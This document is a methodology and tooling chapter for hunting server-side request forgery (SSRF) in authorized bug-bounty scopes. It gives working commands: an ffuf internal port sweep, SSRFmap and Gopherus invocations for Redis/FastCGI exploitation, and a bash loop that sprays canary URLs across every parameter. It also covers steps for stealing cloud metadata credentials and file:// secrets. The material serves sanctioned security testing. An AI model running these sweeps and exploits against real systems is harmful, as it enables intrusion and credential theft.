# Methodology & Tooling

A repeatable end-to-end workflow for hunting SSRF at scale, plus the tools that make each
step fast. Works for a single app or a wide bug-bounty scope. Keep everything inside the
authorized scope, respect rate limits, and route every callback to your own
infrastructure.

---

## End-to-end workflow

### 1. Map the attack surface
- Proxy everything through **Burp** (or Caido/ZAP). Browse the whole app logged-in and
  -out; let proxy history build.
- **Find URL-ish inputs:** grep params/bodies/headers for the sink names in `02` §1
  (`url`, `src`, `callback`, `webhook`, `image_url`, `feed`, `proxy`, `redirect`, …).
  Tools: `katana`, `gau`, `waybackurls`, `hakrawler`, `paramspider`, `arjun`, `x8`;
  extract with `unfurl`, `qsreplace`, dedupe with `uro`.
- **Find feature sinks** (`02` §3–§12): webhooks, link unfurlers, PDF/HTML export, avatar/
  image-by-URL, import-from-URL, SVG/XML/media upload, OAuth `request_uri`/`jwks_uri`,
  health-checkers, screenshot/thumbnail services. These are where the best SSRFs live and
  automated scanners miss them.
- **Fingerprint the fetch client** (`01` table) from error strings and the `User-Agent`
  that reaches your OOB host — it decides scheme/redirect viability.

### 2. Confirm server-side fetch (OOB-first)
- Inject a **unique-per-point** canary `http://‹ID›.‹your-collab›/‹tag›` into every
  candidate and watch **interactsh/Collaborator** for DNS+HTTP hits (`07`). DNS-only still
  confirms.
- ⚑ A reflected URL in a response/error is not proof — require the callback.

### 3. Classify variant + egress
- In-band / blind / semi-blind / time-based (`01`); internet / DNS-only / internal-only /
  metadata-only egress (`07` §2). This picks your whole playbook.

### 4. Reach something that matters
- Point at **metadata** (`04`) and **internal hosts/ports** (`07` scan).
- Blocked? Climb the bypass ladder (`05`): IP encodings → parser confusion → domain/DNS
  tricks → redirect → rebinding → WAF evasion.

### 5. Weaponize
- In-band + metadata → cloud creds (`04`/`08`).
- Blind + reachable fire-and-forget service → protocol smuggling (`06`): gopher→Redis/
  FastCGI/DB/SMTP.
- `file://` → local secrets. Renderer/parser sink → draw internal content into the output
  (`02` §5–§7).

### 6. Escalate + document
- Highest demonstrated impact with a minimal **safe** PoC and the reporting checklist
  (`08`).

---

## Tools

### Proxies / manual
- **Burp Suite** — Repeater, Intruder, **Collaborator** (OAST: DNS+HTTP+SMTP), match/
  replace for header-based SSRF, and the official **URL validation bypass** wordlists
  ([PortSwigger cheat sheet](https://portswigger.net/research/introducing-the-url-validation-bypass-cheat-sheet)).
- **Caido** — fast modern alternative; good automation.
- **ZAP** — free; has SSRF/OOB rules.

### OOB / collaborator
- **interactsh** (`interactsh-client`) — self-hostable OAST: catches DNS, HTTP, SMTP;
  unique subdomains per probe. ★ The default blind-SSRF confirmer.
- **Burp Collaborator** — integrated OAST with subdomain-per-payload.
- **Your own authoritative DNS + logging web server** — for DNS-exfil and full control
  (and for DNS rebinding, run your own flipping zone).

### SSRF-specific exploitation
- **SSRFmap** ([swisskyrepo/SSRFmap](https://github.com/swisskyrepo/SSRFmap)) — takes a
  saved request + target param, runs modules: `readfiles`, `portscan`, `redis`,
  `fastcgi`, `aws`/`gce`/`azure` metadata, `smtp`, `memcache`, `networkscan`, `custom`.
  Specify `LHOST`/`LPORT` for connect-back modules.
  `python3 ssrfmap.py -r req.txt -p url -m readfiles,portscan,redis`.
- **Gopherus** ([tarunkant/Gopherus](https://github.com/tarunkant/Gopherus)) — generates
  gopher payloads for MySQL, PostgreSQL, FastCGI, Redis, Memcached, Zabbix, SMTP.
  `gopherus --exploit fastcgi`.
- **redis-rogue-server / redis-ssrf** — `SLAVEOF`+`MODULE` RCE and RESP payload crafting.
- **See assetnote** [blind-ssrf-chains](https://github.com/assetnote/blind-ssrf-chains) —
  per-product blind SSRF→impact recipes (HTTP and gopher).

### Scanners / detection
- **Nuclei** — many SSRF/OOB templates (`-tags ssrf`), plus product-specific metadata/
  actuator checks; integrates with interactsh.
- **ffuf** — internal port/host sweeping through an in-band sink
  (`-u 'https://t/fetch?url=http://127.0.0.1:FUZZ/' -w ports.txt -mr open`).
- **ground-control / xsshunter-style listeners** — for custom OOB catching.
- **Param discovery:** `arjun`, `x8`, `paramspider`.

### IP/URL mutation helpers
- The PortSwigger URL cheat-sheet data (octal/hex/dword/binary IP encodings + parser-
  confusion strings); PayloadsAllTheThings
  [SSRF list](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Request%20Forgery);
  SecLists `Fuzzing/SSRF`.

### DNS rebinding
- **1u.ms** (`make-…-rebind-…-rr.1u.ms`), **rbndr**, **singularity of origin** (self-host
  a full rebinding attack framework), or your own low-TTL authoritative zone.

---

## Scaling across a wide scope (bug bounty)

```
subdomains → live hosts → crawl + historical URLs → extract params + find feature sinks
   → inject OOB canary (unique subdomain per host/param) into every URL-ish input + header
   → watch interactsh for DNS/HTTP hits (bucket by subdomain → exact vulnerable field)
   → for each hit: classify variant/egress → try metadata + internal scan
   → bypass filters (05) as needed → weaponize (04/06) → escalate (08)
```

Example glue (your scope only):
```bash
# 1) collect + canary-spray, tagging each host in the subdomain so hits self-identify:
gau ‹domain› | uro | grep '=' | while read u; do
  host=$(echo "$u" | unfurl domain)
  echo "$u" | qsreplace "http://$host.‹your-collab›/ssrf"
done | while read p; do curl -skm10 "$p" >/dev/null; done
# 2) run interactsh-client in another pane; a DNS/HTTP hit on <host>.<collab> → that host SSRFs.
```

**Blind everywhere:** also spray the canary into `Host`, `X-Forwarded-Host`, `Referer`,
`Forwarded`, and free-text/webhook fields across the scope; let it marinate — second-order
SSRF often fires minutes/hours later from a backend worker.

> ⚑ Automated "reflected"/scanner hits are leads, not findings. Every candidate needs an
> OOB callback (or in-band internal content) plus a named reached target before you report
> it. Keep all activity in scope, respect rate limits and out-of-scope lists, and never
> point a callback at infrastructure you don't own.
